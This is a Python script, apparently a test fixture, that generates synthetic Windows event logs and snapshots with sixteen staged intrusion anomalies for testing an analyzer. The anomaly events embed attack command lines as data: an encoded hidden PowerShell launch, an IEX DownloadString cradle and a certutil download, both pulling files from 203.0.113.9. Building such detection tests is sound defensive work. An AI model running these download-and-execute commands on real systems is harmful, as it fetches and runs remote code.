"""Deterministic synthetic collector-output generator for windanal tests.

Writes a fake collector output folder (manifest.json, events/*.jsonl, snapshot/*.json)
that follows docs/data-schema.md section 1 and validates against
schema/collection.schema.json. In anomaly mode it also writes expected.json, the list
of findings the analyzer must produce.

Usage:
    python tests/fixtures/make_fixture.py <out_dir> [--clean]

Stdlib only. The spec defines no random elements, so the output does not depend on
the seed; a random.Random(seed) instance is created for API compatibility only.
"""

from __future__ import annotations

import argparse
import json
import random
import re
from datetime import date, datetime, time, timedelta
from pathlib import Path

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

HOST = "TESTHOST"
SID = "S-1-5-21-1111111111-2222222222-3333333333-1001"  # alice
SVC_BACKUP_SID = "S-1-5-21-1111111111-2222222222-3333333333-1005"  # svc_backup (A10)
LOGON_ID = "0x3e7a1"

WINDOW_END = datetime(2026, 12, 13, 12, 0, 0)  # naive UTC
WINDOW_START = WINDOW_END - timedelta(days=14)  # naive UTC
COLLECTED_UTC = "2026-12-13T12:00:00.0000000Z"
DAY0 = date(2026, 11, 29)  # local date of day 0
LOCAL_OFFSET = timedelta(hours=1)  # W. Europe, December: no DST

CH_SEC = "Security"
CH_SYS = "System"
CH_APP = "Application"
CH_LSM = "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational"
CH_PS = "Microsoft-Windows-PowerShell/Operational"
CH_WINPS = "Windows PowerShell"
CH_DEF = "Microsoft-Windows-Windows Defender/Operational"
CH_WLAN = "Microsoft-Windows-WLAN-AutoConfig/Operational"
CH_NETPROF = "Microsoft-Windows-NetworkProfile/Operational"
CH_BITS = "Microsoft-Windows-Bits-Client/Operational"
CH_DNS = "Microsoft-Windows-DNS-Client/Operational"
CH_TASK = "Microsoft-Windows-TaskScheduler/Operational"
CH_WMI = "Microsoft-Windows-WMI-Activity/Operational"
CH_FW = "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall"
CH_DRIVERS = "Microsoft-Windows-DriverFrameworks-UserMode/Operational"
CH_SMB = "Microsoft-Windows-SMBServer/Security"

# Channels from the spec, in spec order, followed by the two extra manifest entries.
CHANNELS = [
    CH_SEC, CH_SYS, CH_APP, CH_LSM, CH_PS, CH_WINPS, CH_DEF, CH_WLAN, CH_NETPROF,
    CH_BITS, CH_DNS, CH_TASK, CH_WMI, CH_FW,
]
ADMIN_CHANNELS = {CH_SEC, CH_SYS, CH_APP}

PROV_SEC = "Microsoft-Windows-Security-Auditing"
PROV_EVENTLOG_SEC = "Microsoft-Windows-Eventlog"
PROV_WINLOGON = "Microsoft-Windows-Winlogon"
PROV_LSM = "Microsoft-Windows-TerminalServices-LocalSessionManager"
PROV_KERNEL = "Microsoft-Windows-Kernel-General"
PROV_WLAN = "Microsoft-Windows-WLAN-AutoConfig"
PROV_NETPROF = "Microsoft-Windows-NetworkProfile"
PROV_DNS = "Microsoft-Windows-DNS-Client"
PROV_BITS = "Microsoft-Windows-Bits-Client"
PROV_DCOM = "Microsoft-Windows-DistributedCOM"
PROV_DEF = "Microsoft-Windows-Windows Defender"
PROV_PS = "Microsoft-Windows-PowerShell"
PROV_TASK = "Microsoft-Windows-TaskScheduler"
PROV_WMI = "Microsoft-Windows-WMI-Activity"
PROV_FW = "Microsoft-Windows-Windows Firewall With Advanced Security"
PROV_USER32 = "User32"
PROV_EVENTLOG = "EventLog"
PROV_SCM = "Service Control Manager"
PROV_APPERR = "Application Error"
PROV_MSI = "MsiInstaller"
PROV_CONTOSO = "ContosoAgent"
PROV_KPOWER = "Microsoft-Windows-Kernel-Power"
PROV_WER = "Microsoft-Windows-WER-SystemErrorReporting"

EXPLORER = "C:\\Windows\\explorer.exe"
CHROME = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
OUTLOOK = "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"
VSCODE = "C:\\Users\\alice\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"
NOTEPAD = "C:\\Windows\\System32\\notepad.exe"
SVCHOST = "C:\\Windows\\System32\\svchost.exe"
UPD = "C:\\Users\\alice\\AppData\\Roaming\\upd.exe"
UPDSVC = "C:\\Users\\alice\\AppData\\Local\\Temp\\updsvc.exe"
INVOICE = "C:\\Users\\alice\\Downloads\\invoice.exe"
WINWORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CMD = "C:\\Windows\\System32\\cmd.exe"
CERTUTIL = "C:\\Windows\\System32\\certutil.exe"
NETSH = "C:\\Windows\\System32\\netsh.exe"

# Hourly process rotation (08:05 .. 16:05), indexed by (hour - 8) % 4.
PROC_ROTATION = [
    (CHROME, EXPLORER, '"chrome.exe"'),
    (OUTLOOK, EXPLORER, '"OUTLOOK.EXE"'),
    (VSCODE, EXPLORER, '"Code.exe"'),
    (NOTEPAD, EXPLORER, "notepad.exe"),
]
# Hourly DNS rotation (08:20 .. 16:20), indexed by (hour - 8) % 4.
DNS_ROTATION = [
    "outlook.office365.com",
    "teams.microsoft.com",
    "github.com",
    "www.google.com",
]

# Snapshot item keys, from docs/data-schema.md section 1.3 (must match the schema).
KEYS_PROCESSES = ["pid", "ppid", "name", "path", "cmdline", "created_utc", "owner", "session_id"]
KEYS_SERVICES = ["name", "display_name", "state", "start_mode", "path", "account", "pid", "service_type", "description"]
KEYS_DRIVERS = ["name", "display_name", "state", "start_mode", "path", "service_type"]
KEYS_TASKS = ["path", "name", "state", "enabled", "hidden", "author", "principal_user", "run_level", "actions",
              "triggers", "last_run_utc", "next_run_utc", "last_result", "xml"]
KEYS_TCP = ["local_address", "local_port", "remote_address", "remote_port", "state", "pid", "process_name",
            "process_path", "created_utc"]
KEYS_UDP = ["local_address", "local_port", "pid", "process_name", "process_path", "created_utc"]
KEYS_DNS = ["entry", "name", "type", "data", "ttl", "status", "section"]
KEYS_ADAPTERS = ["name", "description", "mac", "status", "interface_index", "ipv4", "ipv6", "gateways",
                 "dns_servers", "dhcp", "profile_name", "network_category"]
KEYS_FW_PROFILES = ["name", "enabled", "default_inbound", "default_outbound", "log_allowed", "log_blocked",
                    "log_file", "log_max_kb"]
KEYS_FW_RULES = ["name", "display_name", "group", "profile", "program", "service", "protocol", "local_port",
                 "remote_port", "remote_address", "edge_traversal", "policy_source"]
KEYS_SOFTWARE = ["name", "version", "publisher", "install_date", "install_location", "uninstall_string", "scope", "key"]
KEYS_AUTORUNS = ["location", "name", "command", "scope", "type"]
KEYS_LOCAL_USERS = ["name", "sid", "enabled", "last_logon_utc", "password_last_set_utc", "description"]
KEYS_LOCAL_ADMINS = ["name", "sid", "object_class", "principal_source"]
KEYS_HOTFIXES = ["id", "description", "installed_on", "installed_by"]
KEYS_DEFENDER_STATUS = ["am_running_mode", "antivirus_enabled", "realtime_enabled", "behavior_monitor_enabled",
                        "ioav_enabled", "tamper_protected", "signature_updated_utc", "quick_scan_end_utc",
                        "full_scan_end_utc", "exclusion_path", "exclusion_process", "exclusion_extension"]
KEYS_DEFENDER_THREATS = ["threat_id", "threat_name", "severity_id", "initial_detection_utc",
                         "last_status_change_utc", "process_name", "resources", "action_success", "user", "status_id"]
KEYS_SMB = ["name", "path", "description", "special", "share_type"]
KEYS_HOSTS = ["address", "hostname", "line"]
KEYS_PROXY = ["winhttp_proxy", "user_proxy_enable", "user_proxy_server", "user_auto_config_url"]
KEYS_SIGNATURES = ["path", "exists", "status", "signer_subject", "issuer", "thumbprint", "is_os_binary"]

# Snapshot name -> item keys, in manifest order.
SNAPSHOT_KEYS = {
    "processes": KEYS_PROCESSES,
    "services": KEYS_SERVICES,
    "drivers": KEYS_DRIVERS,
    "scheduled_tasks": KEYS_TASKS,
    "tcp_connections": KEYS_TCP,
    "udp_endpoints": KEYS_UDP,
    "dns_cache": KEYS_DNS,
    "network_adapters": KEYS_ADAPTERS,
    "firewall_profiles": KEYS_FW_PROFILES,
    "firewall_rules": KEYS_FW_RULES,
    "installed_software": KEYS_SOFTWARE,
    "autoruns": KEYS_AUTORUNS,
    "local_users": KEYS_LOCAL_USERS,
    "local_admins": KEYS_LOCAL_ADMINS,
    "hotfixes": KEYS_HOTFIXES,
    "defender_status": KEYS_DEFENDER_STATUS,
    "defender_threats": KEYS_DEFENDER_THREATS,
    "smb_shares": KEYS_SMB,
    "hosts_file": KEYS_HOSTS,
    "proxy": KEYS_PROXY,
    "signatures": KEYS_SIGNATURES,
}
EMPTY_SNAPSHOTS = {"drivers", "dns_cache", "network_adapters", "installed_software", "hotfixes",
                   "defender_threats", "smb_shares", "hosts_file", "proxy"}

# Expected findings, one row per (anomaly, rule). Table order from the spec.
EXPECTED = [
    ("A1", "new_service", "high", "updsvc"),
    ("A2", "new_scheduled_task", "high", "Updater"),
    ("A3", "log_cleared", "high", "Security"),
    ("A4", "brute_force", "high", "203.0.113.50"),
    ("A4", "new_remote_source", "high", "203.0.113.50"),
    ("A5", "new_remote_source", "high", "198.51.100.23"),
    ("A5", "off_hours_activity", "low", ""),
    ("A6", "office_spawns_shell", "high", "winword"),
    ("A6", "suspicious_powershell", "high", ""),
    ("A7", "lolbin", "high", "certutil"),
    ("A8", "exec_from_user_writable", "medium", "invoice.exe"),
    ("A9", "av_disabled", "high", ""),
    ("A9", "av_config_change", "high", "Exclusions"),
    ("A9", "av_detection", "high", "Wacatac"),
    ("A10", "account_created", "medium", "svc_backup"),
    ("A10", "privileged_group_add", "high", ""),
    ("A11", "wmi_persistence", "high", ""),
    ("A12", "firewall_inbound_allow", "high", "Updater"),
    ("A13", "bugcheck", "medium", ""),
    ("A13", "unexpected_shutdown", "medium", ""),
    ("A14", "new_destination", "medium", "203.0.113.9"),
    ("A15", "hourly_spike", "low", ""),
    ("A16", "time_change", "medium", ""),
]


# ---------------------------------------------------------------------------
# Formatting helpers
# ---------------------------------------------------------------------------

def _fmt_utc(utc: datetime) -> str:
    return utc.strftime("%Y-%m-%dT%H:%M:%S") + ".0000000Z"


def _fmt_local(utc: datetime) -> str:
    return (utc + LOCAL_OFFSET).strftime("%Y-%m-%dT%H:%M:%S") + ".0000000+01:00"


def _sanitize(channel: str) -> str:
    return re.sub(r"[^A-Za-z0-9._-]", "_", channel)


def _keywords(channel: str, event_id: int) -> str:
    if channel == CH_SEC:
        return "0x8010000000000000" if event_id == 4625 else "0x8020000000000000"
    return "0x8000000000000000"


def _rec(keys: list[str], **values) -> dict:
    unknown = set(values) - set(keys)
    if unknown:
        raise ValueError(f"unknown snapshot keys: {sorted(unknown)}")
    return {k: values.get(k) for k in keys}


# ---------------------------------------------------------------------------
# Event collection
# ---------------------------------------------------------------------------

class _Events:
    """Collects (local time, channel, ...) tuples; compiled to records later."""

    def __init__(self, rng: random.Random) -> None:
        self.rng = rng  # reserved; the spec defines no random elements
        self.rows: list[tuple] = []

    def add(self, local: datetime, channel: str, provider: str, event_id: int, level: int, data: dict) -> None:
        for key, value in data.items():
            if value is not None and (not isinstance(value, str) or value in ("", "-")):
                raise ValueError(f"bad data value in {channel} {event_id}: {key}={value!r}")
        # Times in the spec are local; store UTC. Sequence number breaks ties deterministically.
        self.rows.append((local - LOCAL_OFFSET, len(self.rows), channel, provider, event_id, level, dict(data)))


def _compile(rows: list[tuple]) -> dict[str, list[dict]]:
    """Filter to the window, sort by time, and assign per-channel record ids."""
    per_channel: dict[str, list[dict]] = {}
    ordered = sorted(rows, key=lambda r: (r[0], r[1]))
    for utc, _seq, channel, provider, event_id, level, data in ordered:
        if not (WINDOW_START <= utc < WINDOW_END):
            continue
        bucket = per_channel.setdefault(channel, [])
        bucket.append({
            "ts_utc": _fmt_utc(utc),
            "ts_local": _fmt_local(utc),
            "host": HOST,
            "channel": channel,
            "provider": provider,
            "event_id": event_id,
            "version": 0,
            "level": level,
            "task": 0,
            "opcode": 0,
            "keywords": _keywords(channel, event_id),
            "record_id": len(bucket) + 1,
            "pid": 4,
            "tid": 100,
            "user_sid": None,
            "activity_id": None,
            "data": data,
            "message": None,
        })
    return per_channel


def _boot(ev: _Events, t: datetime) -> None:
    ev.add(t, CH_SYS, PROV_EVENTLOG, 6005, 4, {})
    ev.add(t, CH_SYS, PROV_KERNEL, 12, 4, {"BuildVersion": "26300"})
    t1 = t + timedelta(minutes=1)
    ev.add(t1, CH_WLAN, PROV_WLAN, 8001, 4, {
        "SSID": "CorpWiFi", "ProfileName": "CorpWiFi", "InterfaceDescription": "Intel Wi-Fi 6",
        "AuthenticationAlgorithm": "WPA2-Enterprise"})
    ev.add(t1, CH_NETPROF, PROV_NETPROF, 10000, 4, {
        "Name": "CorpWiFi", "Category": "1", "Guid": "{11111111-2222-3333-4444-555555555555}"})


def _logon(ev: _Events, t: datetime, logon_type: str = "2") -> None:
    ev.add(t, CH_SYS, PROV_WINLOGON, 7001, 4, {"TSId": "1", "UserSid": SID})
    ev.add(t, CH_LSM, PROV_LSM, 21, 4, {"User": "TESTHOST\\alice", "SessionID": "1", "Address": "LOCAL"})
    ev.add(t, CH_SEC, PROV_SEC, 4624, 0, {
        "TargetUserName": "alice", "TargetDomainName": "TESTHOST", "TargetLogonId": LOGON_ID,
        "LogonType": logon_type, "IpAddress": "127.0.0.1", "IpPort": "0", "WorkstationName": "TESTHOST",
        "ProcessName": SVCHOST, "TargetUserSid": SID})
    ev.add(t, CH_SEC, PROV_SEC, 4672, 0, {
        "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST", "SubjectLogonId": LOGON_ID,
        "PrivilegeList": "SeDebugPrivilege"})


def _logoff(ev: _Events, t: datetime) -> None:
    ev.add(t, CH_SEC, PROV_SEC, 4647, 0, {
        "TargetUserName": "alice", "TargetDomainName": "TESTHOST", "TargetLogonId": LOGON_ID})
    ev.add(t, CH_LSM, PROV_LSM, 23, 4, {"User": "TESTHOST\\alice", "SessionID": "1"})
    ev.add(t, CH_SYS, PROV_WINLOGON, 7002, 4, {"TSId": "1", "UserSid": SID})
    ev.add(t + timedelta(minutes=1), CH_SYS, PROV_USER32, 1074, 4, {
        "param1": "C:\\Windows\\System32\\RuntimeBroker.exe (TESTHOST)", "param2": "TESTHOST",
        "param3": "Other (Unplanned)", "param4": "0x0", "param5": "power off", "param6": None,
        "param7": "TESTHOST\\alice"})
    t2 = t + timedelta(minutes=2)
    ev.add(t2, CH_SYS, PROV_EVENTLOG, 6006, 4, {})
    ev.add(t2, CH_SYS, PROV_KERNEL, 13, 4, {})


def _proc_start(ev: _Events, t: datetime, image: str, parent: str, cmd: str,
                new_pid: str = "0x1a2c", level: int = 0) -> None:
    ev.add(t, CH_SEC, PROV_SEC, 4688, level, {
        "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST", "SubjectLogonId": LOGON_ID,
        "NewProcessName": image, "ParentProcessName": parent, "CommandLine": cmd,
        "NewProcessId": new_pid, "TargetUserName": None})


def _dns(ev: _Events, t: datetime, name: str) -> None:
    ev.add(t, CH_DNS, PROV_DNS, 3008, 4, {"QueryName": name, "QueryStatus": "0", "QueryResults": "52.96.0.1;"})


def _dcom(ev: _Events, t: datetime) -> None:
    ev.add(t, CH_SYS, PROV_DCOM, 10016, 3, {
        "param1": "application-specific", "param2": "Local", "param3": "Activation"})


def _service_pair(ev: _Events, t: datetime) -> None:
    ev.add(t, CH_SYS, PROV_SCM, 7036, 4, {"param1": "Windows Update", "param2": "running"})
    ev.add(t + timedelta(minutes=10), CH_SYS, PROV_SCM, 7036, 4, {"param1": "Windows Update", "param2": "stopped"})


def _baseline(ev: _Events, day: date, dow: int, day_no: int) -> None:
    def at(h: int, mi: int = 0, s: int = 0) -> datetime:
        return datetime.combine(day, time(h, mi, s))

    if dow < 5:  # Monday to Friday
        _boot(ev, at(7, 50))
        _logon(ev, at(7, 55))
        for h in range(8, 17):
            image, parent, cmd = PROC_ROTATION[(h - 8) % 4]
            _proc_start(ev, at(h, 5), image, parent, cmd)
            _dns(ev, at(h, 20), DNS_ROTATION[(h - 8) % 4])
            _dcom(ev, at(h, 40))
            _dcom(ev, at(h, 40))
        _service_pair(ev, at(10, 0))
        _service_pair(ev, at(15, 0))
        ev.add(at(11, 0), CH_BITS, PROV_BITS, 59, 4, {
            "name": "Windows Update", "url": "http://download.windowsupdate.com/c/msdownload/update/x.cab",
            "bytesTransferred": "0"})
        ev.add(at(11, 2), CH_BITS, PROV_BITS, 60, 4, {
            "name": "Windows Update", "url": "http://download.windowsupdate.com/c/msdownload/update/x.cab",
            "bytesTransferred": "1048576", "bytesTotal": "1048576", "hr": "0"})
        ev.add(at(12, 0), CH_SEC, PROV_SEC, 4800, 0, {
            "TargetUserName": "alice", "TargetDomainName": "TESTHOST", "TargetLogonId": LOGON_ID,
            "SessionId": "1"})
        ev.add(at(12, 45), CH_SEC, PROV_SEC, 4801, 0, {
            "TargetUserName": "alice", "TargetDomainName": "TESTHOST", "TargetLogonId": LOGON_ID,
            "SessionId": "1"})
        _logon(ev, at(12, 45), logon_type="7")
        _logoff(ev, at(17, 30))
    elif dow == 5:  # Saturday short session
        _boot(ev, at(10, 0))
        _logon(ev, at(10, 5))
        _proc_start(ev, at(10, 30), CHROME, EXPLORER, '"chrome.exe"')
        _logoff(ev, at(12, 0))

    # Every day.
    ev.add(at(9, 30), CH_DEF, PROV_DEF, 1150, 4, {
        "Product Name": "Microsoft Defender Antivirus", "Platform version": "4.18.1"})

    # Odd day numbers.
    if day_no % 2 == 1:
        ev.add(at(14, 10), CH_APP, PROV_APPERR, 1000, 2, {
            "AppName": "flaky.exe", "AppVersion": "1.0.0.0", "ModuleName": "flaky.dll", "ExceptionCode": "c0000005",
            "AppPath": "C:\\Program Files\\Flaky\\flaky.exe", "ModulePath": "C:\\Program Files\\Flaky\\flaky.dll",
            "ProcessId": "0x1b2c"})

    # Day 3 only.
    if day_no == 3:
        ev.add(at(13, 0), CH_APP, PROV_MSI, 1033, 4, {
            "_1": "Contoso Tool", "_2": "2.1.0", "_3": "1033", "_4": "0", "_5": "Contoso Ltd"})

    # Days 2, 6 and 10.
    if day_no in (2, 6, 10):
        ev.add(at(14, 30), CH_PS, PROV_PS, 4104, 5, {
            "MessageNumber": "1", "MessageTotal": "1",
            "ScriptBlockText": "Get-ChildItem C:\\Temp | Sort-Object Length",
            "ScriptBlockId": "{aaaaaaaa-0000-0000-0000-0000000000" + f"{day_no:02d}" + "}",
            "Path": None})


def _anomalies(ev: _Events) -> None:
    def at(day_no: int, h: int, mi: int = 0, s: int = 0) -> datetime:
        return datetime.combine(DAY0 + timedelta(days=day_no), time(h, mi, s))

    # A1: new service from a user-writable path.
    ev.add(at(12, 14, 0), CH_SYS, PROV_SCM, 7045, 4, {
        "ServiceName": "updsvc", "ImagePath": UPDSVC, "ServiceType": "user mode service",
        "StartType": "auto start", "AccountName": "LocalSystem"})
    ev.add(at(12, 14, 0), CH_SEC, PROV_SEC, 4697, 0, {
        "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST", "SubjectLogonId": LOGON_ID,
        "ServiceName": "updsvc", "ServiceFileName": UPDSVC, "ServiceType": "0x10", "ServiceStartType": "2",
        "ServiceAccount": "LocalSystem"})

    # A2: scheduled task created at 14:05, deleted at 17:05.
    ev.add(at(12, 14, 5), CH_SEC, PROV_SEC, 4698, 0, {
        "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST", "SubjectLogonId": LOGON_ID,
        "TaskName": "\\Updater",
        "TaskContent": "<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-nop -w hidden -enc "
                       "SQBFAFgA</Arguments></Exec></Actions></Task>"})
    ev.add(at(12, 14, 5), CH_TASK, PROV_TASK, 106, 4, {
        "TaskName": "\\Updater", "UserContext": "TESTHOST\\alice"})
    ev.add(at(12, 17, 5), CH_SEC, PROV_SEC, 4699, 0, {
        "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST", "SubjectLogonId": LOGON_ID,
        "TaskName": "\\Updater"})

    # A3: Security log cleared.
    ev.add(at(13, 3, 0), CH_SEC, PROV_EVENTLOG_SEC, 1102, 4, {
        "SubjectUserSid": SID, "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST",
        "SubjectLogonId": LOGON_ID})

    # A4: 30 failed RDP-style logons 10 s apart, then one success from the same source.
    start = at(12, 13, 0, 0)
    for i in range(30):
        ev.add(start + timedelta(seconds=10 * i), CH_SEC, PROV_SEC, 4625, 0, {
            "TargetUserName": "administrator", "TargetDomainName": "TESTHOST", "LogonType": "3",
            "IpAddress": "203.0.113.50", "IpPort": "50123", "WorkstationName": "KALI", "Status": "0xc000006d",
            "SubStatus": "0xc000006a", "FailureReason": "%%2313", "ProcessName": None})
    ev.add(at(12, 13, 6, 0), CH_SEC, PROV_SEC, 4624, 0, {
        "TargetUserName": "administrator", "TargetDomainName": "TESTHOST", "TargetLogonId": "0x99",
        "LogonType": "3", "IpAddress": "203.0.113.50", "IpPort": "50124", "WorkstationName": "KALI",
        "ProcessName": None})

    # A5: off-hours RDP logon from a new external address.
    ev.add(at(13, 2, 30), CH_SEC, PROV_SEC, 4624, 0, {
        "TargetUserName": "alice", "TargetDomainName": "TESTHOST", "TargetLogonId": "0x77", "LogonType": "10",
        "IpAddress": "198.51.100.23", "IpPort": "3390", "WorkstationName": "UNKNOWN", "ProcessName": SVCHOST})
    ev.add(at(13, 2, 30), CH_LSM, PROV_LSM, 21, 4, {
        "User": "TESTHOST\\alice", "SessionID": "2", "Address": "198.51.100.23"})

    # A6: Word spawns PowerShell with an encoded command and a download cradle.
    ev.add(at(12, 14, 20), CH_SEC, PROV_SEC, 4688, 0, {
        "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST", "SubjectLogonId": LOGON_ID,
        "NewProcessName": POWERSHELL, "ParentProcessName": WINWORD,
        "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
        "NewProcessId": "0x2bcd", "TargetUserName": None})
    ev.add(at(12, 14, 20), CH_PS, PROV_PS, 4104, 3, {
        "MessageNumber": "1", "MessageTotal": "1",
        "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')",
        "ScriptBlockId": "{bbbbbbbb-0000-0000-0000-000000000001}", "Path": None})

    # A7: certutil download.
    _proc_start(ev, at(12, 14, 25), CERTUTIL, CMD,
                "certutil.exe -urlcache -split -f http://203.0.113.9/x.bin C:\\Users\\Public\\x.bin")

    # A8: execution of a file from the user's Downloads folder.
    _proc_start(ev, at(12, 14, 30), INVOICE, EXPLORER, '"C:\\Users\\alice\\Downloads\\invoice.exe"')

    # A9: Defender disabled for a public path, then a detection of the dropped file.
    ev.add(at(12, 14, 35), CH_DEF, PROV_DEF, 5001, 3, {"Product Name": "Microsoft Defender Antivirus"})
    ev.add(at(12, 14, 36), CH_DEF, PROV_DEF, 5007, 4, {
        "Product Name": "Microsoft Defender Antivirus", "Old Value": None,
        "New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Users\\Public = 0x0"})
    ev.add(at(12, 14, 37), CH_DEF, PROV_DEF, 1116, 3, {
        "Threat Name": "Trojan:Win32/Wacatac.B!ml", "Severity Name": "Severe",
        "Path": "file:_C:\\Users\\alice\\Downloads\\invoice.exe", "Process Name": EXPLORER,
        "Detection User": "TESTHOST\\alice", "Action Name": "Not Applicable"})

    # A10: new account added to Administrators.
    ev.add(at(12, 15, 0), CH_SEC, PROV_SEC, 4720, 0, {
        "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST", "SubjectLogonId": LOGON_ID,
        "TargetUserName": "svc_backup", "TargetDomainName": "TESTHOST", "TargetSid": SVC_BACKUP_SID})
    ev.add(at(12, 15, 0), CH_SEC, PROV_SEC, 4732, 0, {
        "SubjectUserName": "alice", "SubjectDomainName": "TESTHOST", "SubjectLogonId": LOGON_ID,
        "MemberName": None, "MemberSid": SVC_BACKUP_SID, "TargetUserName": "Administrators",
        "TargetDomainName": "Builtin", "TargetSid": "S-1-5-32-544"})

    # A11: WMI event subscription.
    ev.add(at(12, 15, 10), CH_WMI, PROV_WMI, 5861, 4, {
        "Namespace": "//./root/subscription", "ESS": "BadFilter",
        "CONSUMER": "CommandLineEventConsumer=\"BadConsumer\"", "PossibleCause": "Binding EventFilter"})

    # A12: inbound firewall allow rule for a user-writable program.
    ev.add(at(12, 15, 20), CH_FW, PROV_FW, 2097, 4, {
        "RuleId": "{99999999-0000-0000-0000-000000000001}", "RuleName": "Updater", "Origin": "1",
        "ApplicationPath": UPD, "ServiceName": None, "Direction": "1", "Protocol": "6", "LocalPorts": "4444",
        "RemotePorts": None, "Action": "3", "Profiles": "7", "ModifyingUser": SID,
        "ModifyingApplication": NETSH, "ErrorCode": "0"})

    # A13: two unexpected reboots (bugcheck 0x9f) on day 11.
    for h in (9, 10):
        ev.add(at(11, h, 0), CH_SYS, PROV_KPOWER, 41, 1, {"BugcheckCode": "159", "PowerButtonTimestamp": "0"})
    ev.add(at(11, 9, 1), CH_SYS, PROV_EVENTLOG, 6008, 2, {"_1": "09:00:00", "_2": "2026-12-10"})
    ev.add(at(11, 9, 2), CH_SYS, PROV_WER, 1001, 2, {
        "param1": "0x0000009f (0x3, 0x0, 0x0, 0x0)", "param2": "C:\\Windows\\MEMORY.DMP",
        "param3": "121026-1-01"})

    # A14: BITS transfer to a new destination.
    ev.add(at(12, 15, 30), CH_BITS, PROV_BITS, 59, 4, {
        "name": "upd", "url": "http://203.0.113.9/payload.bin", "bytesTransferred": "0"})

    # A15: 300 warnings spread evenly over 15:00-15:59 (one every 12 s).
    hour_start = at(12, 15, 0, 0)
    for i in range(300):
        ev.add(hour_start + timedelta(seconds=12 * i), CH_APP, PROV_CONTOSO, 3001, 3, {"_1": "retrying"})

    # A16: clock moved back two hours by a temp executable.
    ev.add(at(12, 16, 0), CH_SYS, PROV_KERNEL, 1, 4, {
        "NewTime": "2026-12-11T13:00:00.0000000Z", "OldTime": "2026-12-11T15:00:00.0000000Z",
        "ProcessName": "C:\\Users\\alice\\AppData\\Local\\Temp\\t.exe", "ProcessID": "0x1f00",
        "TimeDeltaInMs": "-7200000", "Reason": "1"})


# ---------------------------------------------------------------------------
# Snapshots
# ---------------------------------------------------------------------------

def _snapshot_items(anomalies: bool) -> dict[str, list[dict]]:
    snaps: dict[str, list[dict]] = {name: [] for name in SNAPSHOT_KEYS}

    snaps["processes"] = [
        _rec(KEYS_PROCESSES, pid=1000, ppid=900, name="explorer.exe", path=EXPLORER),
        _rec(KEYS_PROCESSES, pid=2000, ppid=1000, name="chrome.exe", path=CHROME),
    ]
    snaps["services"] = [
        _rec(KEYS_SERVICES, name="wuauserv", state="Running", start_mode="Manual",
             path="C:\\Windows\\system32\\svchost.exe -k netsvcs -p", account="LocalSystem"),
    ]
    snaps["scheduled_tasks"] = [
        _rec(KEYS_TASKS, path="\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan",
             name="Schedule Scan", state="Ready",
             actions=[{"execute": "%systemroot%\\system32\\usoclient.exe", "arguments": "StartScan",
                       "working_dir": None, "class_id": None}],
             triggers=[{"type": "Daily", "enabled": True, "start": "2026-01-01T03:00:00",
                        "repetition_interval": None}],
             xml=None),
    ]
    snaps["tcp_connections"] = [
        _rec(KEYS_TCP, local_address="0.0.0.0", local_port=135, state="Listen", pid=900,
             process_name="svchost.exe", process_path=SVCHOST),
        _rec(KEYS_TCP, local_address="192.168.1.20", local_port=50000, remote_address="52.96.0.1",
             remote_port=443, state="Established", pid=2000, process_name="chrome.exe", process_path=CHROME),
    ]
    snaps["udp_endpoints"] = [
        _rec(KEYS_UDP, local_address="0.0.0.0", local_port=5353, pid=2000, process_name="chrome.exe",
             process_path=CHROME),
    ]
    snaps["signatures"] = [
        _rec(KEYS_SIGNATURES, path=EXPLORER, exists=True, status="Valid", signer_subject="CN=Microsoft Windows",
             is_os_binary=True),
        _rec(KEYS_SIGNATURES, path=CHROME, exists=True, status="Valid", signer_subject="CN=Google LLC"),
        _rec(KEYS_SIGNATURES, path=SVCHOST, exists=True, status="Valid", signer_subject="CN=Microsoft Windows",
             is_os_binary=True),
    ]
    snaps["defender_status"] = [
        _rec(KEYS_DEFENDER_STATUS, realtime_enabled=True, antivirus_enabled=True,
             exclusion_path=["C:\\Users\\Public"] if anomalies else [], exclusion_process=[],
             exclusion_extension=[]),
    ]
    snaps["firewall_profiles"] = [
        _rec(KEYS_FW_PROFILES, name=name, enabled=True, log_allowed=False, log_blocked=False)
        for name in ("Domain", "Private", "Public")
    ]
    snaps["firewall_rules"] = [
        _rec(KEYS_FW_RULES, name="Core Networking - DHCP", service="dhcp", protocol="UDP", local_port="68"),
    ]
    snaps["local_admins"] = [
        _rec(KEYS_LOCAL_ADMINS, name="TESTHOST\\Administrator"),
        _rec(KEYS_LOCAL_ADMINS, name="TESTHOST\\alice", sid=SID),
    ]
    snaps["local_users"] = [
        _rec(KEYS_LOCAL_USERS, name="alice", sid=SID),
        _rec(KEYS_LOCAL_USERS, name="Administrator", enabled=False),
    ]

    snaps["autoruns"] = []
    if anomalies:  # (A) items: only appended when anomalies are on
        snaps["processes"].append(
            _rec(KEYS_PROCESSES, pid=3000, ppid=1000, name="upd.exe", path=UPD, cmdline=UPD))
        snaps["services"].append(
            _rec(KEYS_SERVICES, name="updsvc", state="Running", start_mode="Auto", path=UPDSVC,
                 account="LocalSystem"))
        snaps["tcp_connections"].append(
            _rec(KEYS_TCP, local_address="0.0.0.0", local_port=4444, state="Listen", pid=3000,
                 process_name="upd.exe", process_path=UPD))
        snaps["autoruns"].append(
